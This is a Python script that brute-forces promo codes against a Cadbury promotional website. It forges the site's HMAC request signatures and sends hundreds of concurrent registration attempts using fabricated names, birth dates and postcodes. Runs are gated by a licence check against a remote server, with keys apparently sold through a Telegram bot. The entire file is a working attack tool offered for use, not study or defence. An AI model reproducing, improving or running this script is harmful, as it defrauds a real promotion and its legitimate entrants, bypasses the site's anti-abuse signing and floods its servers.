import requests
import json
import base64
import hmac
import hashlib
import random
import string
import time
import urllib.parse
import threading
import os
import sys
import uuid

# ============================================================
# 🔥 MADE BY MANTH , PRO CODERS 🔥
# ============================================================

BASE_URL = "https://cadburybakespromo.com"
MAX_WORKERS = 499
TIMEOUT = 20
VALID_FILE = "valid_codes.txt"

# API Server URL (Admin's server)
API_SERVER = "https://lyndia-subpericardiac-jaleesa.ngrok-free.dev"  # Replace with your server IP

# Generate unique session ID for this device
SESSION_ID = str(uuid.uuid4())

found_valid = False
valid_code = None
stats_lock = threading.Lock()
should_stop = False
force_stop = False
api_key = None

PATTERNS = [
    "LLLDLLLDLL",
    "LLLLLLLLDL",
    "LLLLLLLLLL"
]

# ============= ONLINE API VALIDATION =============

def validate_api_key(api_key):
    """
    Validate API key online via server
    Returns: (is_valid, message, remaining_time, force_close)
    """
    try:
        response = requests.post(
            f"{API_SERVER}/api/validate",
            json={'api_key': api_key, 'session_id': SESSION_ID},
            timeout=10
        )
        
        if response.status_code == 200:
            data = response.json()
            return (
                data.get('valid', False), 
                data.get('message', ''), 
                data.get('remaining', ''),
                data.get('force_close', False)
            )
        else:
            return False, f"Server error: {response.status_code}", "", False
            
    except requests.exceptions.ConnectionError:
        return False, "Cannot connect to server! Contact admin.", "", False
    except requests.exceptions.Timeout:
        return False, "Server timeout! Try again.", "", False
    except Exception as e:
        return False, f"Error: {str(e)}", "", False

def check_force_stop(api_key):
    """Check if API key has been force stopped"""
    global force_stop
    try:
        response = requests.get(
            f"{API_SERVER}/api/check",
            params={'api_key': api_key, 'session_id': SESSION_ID},
            timeout=5
        )
        
        if response.status_code == 200:
            data = response.json()
            if data.get('force_close', False):
                force_stop = True
                return True
        return False
    except:
        return False

def clear_session(api_key):
    """Clear session when script stops"""
    try:
        requests.post(
            f"{API_SERVER}/api/clear_session",
            json={'api_key': api_key},
            timeout=3
        )
    except:
        pass

# ============= ORIGINAL SCRIPT FUNCTIONS =============

def generate_code():
    pattern = random.choice(PATTERNS)
    code = []
    for ch in pattern:
        if ch == 'L':
            code.append(random.choice(string.ascii_uppercase))
        elif ch == 'D':
            code.append(random.choice(string.digits))
    return ''.join(code)

def generate_master_key():
    return str(random.randint(1000000000, 9999999999))

def generate_user_data():
    first_names = ["Raj","Amit","Priya","Vikram","Sneha","Rahul","Anita","Deepak","Neha","Sanjay"]
    last_names = ["Singh","Kumar","Sharma","Patel","Verma","Reddy","Gupta","Joshi","Rao","Malhotra"]
    name = f"{random.choice(first_names)} {random.choice(last_names)}"
    year = random.randint(1960, 2005)
    month = random.randint(1, 12)
    day = random.randint(1, 28)
    age = f"{year:04d}-{month:02d}-{day:02d}"
    pincode = str(random.randint(100000, 999999))
    mobile = str(random.choice([6,7,8,9])) + ''.join(random.choices(string.digits, k=9))
    return {"name": name, "age": age, "pincode": pincode, "mobile": mobile}

def create_session():
    master_key = generate_master_key()
    headers = {
        "Accept": "application/json",
        "Content-Type": "application/json",
        "Origin": BASE_URL,
        "Referer": f"{BASE_URL}/",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    }
    cookies = {'casdbury-blockbuster-id': master_key}
    payload = {"masterKey": master_key}
    try:
        resp = requests.post(f"{BASE_URL}/api/users", json=payload, headers=headers, cookies=cookies, timeout=TIMEOUT)
        if resp.status_code == 200:
            data = resp.json()
            if "resp" in data:
                decoded_str = base64.b64decode(data["resp"]).decode()
                decoded = json.loads(decoded_str)
                if decoded.get("statusCode") == 200:
                    return decoded.get("userKey"), decoded.get("dataKey")
    except:
        pass
    return None, None

def generate_signature(payload, user_key, data_key):
    payload_str = json.dumps(payload, separators=(",", ":"))
    part_a = base64.b64encode(payload_str.encode()).decode()
    ts = str(payload["t"])
    part_u = base64.b64encode(ts.encode()).decode()
    hmac_key = data_key[4:18].encode()
    string_to_sign = f"{part_u}.{part_a}"
    hmac_obj = hmac.new(hmac_key, string_to_sign.encode(), hashlib.sha256)
    hmac_result = hmac_obj.hexdigest()
    part_f = base64.b64encode(hmac_result.encode()).decode()
    m = random.randint(1, 6)
    k = random.randint(2, 8)
    h_rand = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(k))
    signature = f"{k}{m}{part_f[0:m]}{h_rand}{part_f[m:]}"
    data_field = f"{urllib.parse.quote_plus(part_u)}.{urllib.parse.quote_plus(part_a)}.{urllib.parse.quote_plus(signature)}"
    return data_field

def register_code(user_key, data_key, code, user_data):
    timestamp = int(time.time() * 1000)
    payload = {
        "code": code,
        "name": user_data["name"],
        "mobile": user_data["mobile"],
        "age": user_data["age"],
        "pincode": user_data["pincode"],
        "agree1": True,
        "promotionalConsent": True,
        "userKey": user_key,
        "t": timestamp
    }
    data_field = generate_signature(payload, user_key, data_key)
    body = f"userKey={user_key}&data={data_field}"
    headers = {
        "Accept": "*/*",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Origin": BASE_URL,
        "Referer": f"{BASE_URL}/",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    }
    url = f"{BASE_URL}/api/users/register/{user_key}"
    try:
        resp = requests.post(url, params={"t": timestamp}, data=body, headers=headers, timeout=TIMEOUT)
        text = resp.text
        try:
            resp_data = resp.json()
            if "resp" in resp_data:
                decoded_str = base64.b64decode(resp_data["resp"]).decode()
                decoded = json.loads(decoded_str)
                decoded["http_status"] = resp.status_code
                return decoded
            return {"statusCode": resp.status_code, "http_status": resp.status_code, "raw": resp_data}
        except:
            return {"statusCode": resp.status_code, "http_status": resp.status_code, "message": text[:100]}
    except Exception as e:
        return {"statusCode": 0, "http_status": 0, "message": str(e)}

def worker(thread_id, user_key, data_key, user_data, api_key):
    global found_valid, valid_code, should_stop, force_stop
    request_count = 0
    
    while not found_valid and not should_stop and not force_stop:
        request_count += 1
        
        # Check API every 3 requests (faster detection)
        if request_count % 3 == 0:
            # Check if force stopped
            if check_force_stop(api_key):
                force_stop = True
                print(f"\n🔴 FORCE STOP: API key was changed from bot!")
                print("⏹ Script stopping immediately...")
                break
            
            valid, msg, remaining, force_close = validate_api_key(api_key)
            if not valid or force_close:
                if force_close:
                    print(f"\n🔴 API key is running on another device! Stopping...")
                else:
                    print(f"\n❌ {msg}")
                print("⏹ Script stopping...")
                should_stop = True
                break
        
        code = generate_code()
        response = register_code(user_key, data_key, code, user_data)
        status = response.get("statusCode", 0)
        http_status = response.get("http_status", 0)

        print(f"\n[Thread-{thread_id:02d}] Code: {code} | HTTP {http_status}")
        if "resp" in response and response["resp"]:
            try:
                decoded_str = base64.b64decode(response["resp"]).decode()
                decoded = json.loads(decoded_str)
                print(f"   Response: {json.dumps(decoded, indent=2)}")
            except:
                print(f"   Response: {response}")
        else:
            print(f"   Response: {json.dumps(response, indent=2)}")

        if status == 200 or http_status == 200:
            found_valid = True
            valid_code = code
            print(f"\n{'='*60}")
            print(f"🎉🎉 VALID CODE FOUND: {code} 🎉🎉")
            print(f"{'='*60}")
            with open(VALID_FILE, "a") as f:
                f.write(f"{code}\n")
            break

        time.sleep(random.uniform(0.02, 0.08))

def force_stop_check_thread(api_key):
    """Thread to continuously check for force stop"""
    global force_stop, should_stop
    while not should_stop and not force_stop and not found_valid:
        try:
            response = requests.get(
                f"{API_SERVER}/api/check",
                params={'api_key': api_key, 'session_id': SESSION_ID},
                timeout=3
            )
            if response.status_code == 200:
                data = response.json()
                if data.get('force_close', False):
                    force_stop = True
                    print(f"\n🔴 FORCE STOP DETECTED: API key changed from bot!")
                    print("⏹ Script stopping immediately...")
                    break
                # Also check if key is still valid
                if not data.get('valid', False):
                    should_stop = True
                    print(f"\n❌ API key is no longer valid!")
                    print("⏹ Script stopping...")
                    break
        except:
            pass
        time.sleep(2)  # Check every 2 seconds

def main():
    global found_valid, valid_code, should_stop, force_stop, api_key
    
    print("="*60)
    print("🔥 MADE BY MANTH , PRO CODERS 🔥")
    print("="*60)
    print("🔥 CADBURY BRUTE FORCE (ONLINE API VALIDATED)")
    print("="*60)
    print(f"🖥️ Device ID: {SESSION_ID[:8]}...")
    
    # Check server connection
    print("\n⏳ Connecting to validation server...")
    try:
        test = requests.get(f"{API_SERVER}/api/check", timeout=5)
        if test.status_code != 200:
            print("❌ Server offline! Contact admin.")
            return
    except:
        print("❌ Cannot connect to server! Contact admin.")
        return
    print("✅ Server connected!")
    
    # Get API key
    print("\n🔑 Enter your API key from bot:")
    api_key = input("API Key: ").strip()
    
    if not api_key:
        print("❌ API key required!")
        return
    
    # Validate API
    print("\n⏳ Validating API key...")
    valid, msg, remaining, force_close = validate_api_key(api_key)
    print(f"\n{msg}")
    
    if not valid:
        if force_close:
            print("\n🔴 This API key is already running on another device!")
            print("💡 Stop the script on the other device first.")
        else:
            print("\n❌ Invalid or expired API key!")
            print("💡 Get new API from bot: @CAMPLOOTERS0005_bot")
        return
    
    if force_close:
        print("\n🔴 This API key is already running on another device!")
        print("💡 Stop the script on the other device first.")
        return
    
    print(f"📅 {remaining}")
    
    # Get mobile number
    print("\n" + "="*60)
    mobile = input("📱 Mobile (10 digits): ").strip()
    if not mobile.isdigit() or len(mobile) != 10:
        print("❌ Invalid mobile.")
        return

    user_data = generate_user_data()
    user_data["mobile"] = mobile
    print(f"👤 {user_data['name']} | {user_data['age']} | {user_data['pincode']}")

    print("\n⏳ Creating session...")
    user_key, data_key = create_session()
    if not user_key or not data_key:
        print("❌ Session failed.")
        return
    print(f"✅ UserKey: {user_key}")
    print(f"✅ Key slice: {data_key[4:18]}")
    print(f"\n🚀 Started with {MAX_WORKERS} threads. Looking for valid code...")
    print(f"⏰ API checked every 3 requests...")
    print("🔄 This API key is now locked to this device.")
    print("🔴 If API key is changed from bot, script will stop instantly.")
    print("\n" + "="*60)

    # Start force stop monitor thread
    monitor_thread = threading.Thread(target=force_stop_check_thread, args=(api_key,), daemon=True)
    monitor_thread.start()

    threads = []
    for i in range(MAX_WORKERS):
        t = threading.Thread(target=worker, args=(i+1, user_key, data_key, user_data, api_key))
        t.daemon = True
        t.start()
        threads.append(t)

    try:
        last_check = time.time()
        while not found_valid and not should_stop and not force_stop:
            time.sleep(0.5)
            
            # Show remaining time every 30 seconds
            if time.time() - last_check > 30:
                last_check = time.time()
                valid, msg, remaining, force_close = validate_api_key(api_key)
                if valid and not force_close:
                    print(f"\n📅 {remaining}")
                elif force_close:
                    print(f"\n🔴 API key running on another device! Stopping...")
                    should_stop = True
                    break
                elif not valid:
                    print(f"\n❌ {msg}")
                    print("⏹ Script stopping...")
                    should_stop = True
                    break
                    
    except KeyboardInterrupt:
        print("\n⏹ Stopping...")
        should_stop = True

    # Force stop all threads
    force_stop = True
    found_valid = True
    
    # Clear session on exit
    try:
        requests.post(
            f"{API_SERVER}/api/clear_session",
            json={'api_key': api_key},
            timeout=3
        )
        print("✅ Session cleared.")
    except:
        pass

    for t in threads:
        t.join(timeout=0.5)

    if valid_code:
        print(f"\n✅ Valid code saved to {VALID_FILE}: {valid_code}")
    elif force_stop and not valid_code:
        print("\n🔴 Script stopped due to API key change from bot!")
    elif should_stop:
        print("\n🔴 Script stopped due to API key conflict or expiration.")
    else:
        print("\n⌛ No valid code found.")

if __name__ == "__main__":
    try:
        import requests
    except ImportError:
        os.system("pip install requests")
        import requests
    
    main()